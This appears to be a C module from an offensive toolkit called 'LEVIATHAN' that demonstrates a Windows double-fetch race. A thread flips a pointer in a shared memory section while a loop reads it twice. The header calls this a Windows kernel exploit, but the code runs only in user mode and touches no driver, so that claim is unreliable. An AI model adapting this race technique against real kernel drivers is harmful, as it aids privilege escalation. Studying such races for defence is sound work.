/*
 * LEVIATHAN — WINDOWS DOUBLE FETCH (SHARED SECTION)
 *
 * Exploits a double-fetch vulnerability in Windows kernel:
 * a kernel driver fetches a user-supplied pointer from a shared
 * section twice — once for validation, once for use. A racing
 * thread flips the pointer between a benign buffer and a
 * kernel write target between the two fetches.
 *
 * Math:
 *   Fetch 1 (validate): ptr = &benign_buffer (passes checks)
 *   [race window]
 *   Fetch 2 (use):      ptr = &kernel_target (bypasses checks)
 *   Probability: P(success) = race_window / total_window
 *   Achievable: ~1 in 100,000 on a loaded system
 */

#include "../include/advanced.h"

static volatile LONG g_df_stop = 0;
static volatile LONG g_df_flip = 0;

static DWORD WINAPI double_fetch_flipper(LPVOID param) {
    volatile void **target_ptr = (volatile void **)param;

    /* Two buffers: benign (passes validation) and malicious (write target) */
    static u8 benign_buffer[4096];
    static u8 mal_buffer[4096];
    memset(benign_buffer, 0x41, sizeof(benign_buffer));
    memset(mal_buffer, 0xCC, sizeof(mal_buffer));

    while (!g_df_stop) {
        *target_ptr = benign_buffer;
        /* Make the window as tight as possible */
        for (volatile int i = 0; i < 10; i++);  /* spin */
        *target_ptr = mal_buffer;
        for (volatile int i = 0; i < 10; i++);
        InterlockedIncrement(&g_df_flip);
    }
    return 0;
}

void ad_win_double_fetch(void) {
    /* Create a shared section (user-kernel shared memory) */
    HANDLE hMap = CreateFileMappingA(INVALID_HANDLE_VALUE, NULL,
                                      PAGE_READWRITE, 0, 4096, "LvSharedSec");
    if (!hMap) return;

    volatile void **shared_ptr = (volatile void **)MapViewOfFile(
        hMap, FILE_MAP_ALL_ACCESS, 0, 0, 4096);
    if (!shared_ptr) { CloseHandle(hMap); return; }

    /* Start the flipper thread */
    HANDLE hFlipper = CreateThread(NULL, 0, double_fetch_flipper, (LPVOID)shared_ptr, 0, NULL);

    /* Simulate the vulnerable driver behavior: fetch twice */
    g_df_stop = 0;
    g_df_flip = 0;

    for (int round = 0; round < 300000 && !g_df_stop; round++) {
        /* Fetch 1: validation */
        void *ptr1 = (void *)*shared_ptr;

        /* Small delay to widen the race window */
        for (volatile int i = 0; i < 5; i++);

        /* Fetch 2: use */
        void *ptr2 = (void *)*shared_ptr;

        /* If ptr1 != ptr2, we caught the race — a real driver
         * would have validated ptr1 but used ptr2 */
        if (ptr1 != ptr2) {
            /* Race won — in a real exploit, the kernel would
             * now be operating on the malicious buffer */
            break;
        }
    }

    g_df_stop = 1;
    if (hFlipper) {
        WaitForSingleObject(hFlipper, 1000);
        CloseHandle(hFlipper);
    }

    UnmapViewOfFile((LPCVOID)shared_ptr);
    CloseHandle(hMap);

    g_state.mod_count++;
}
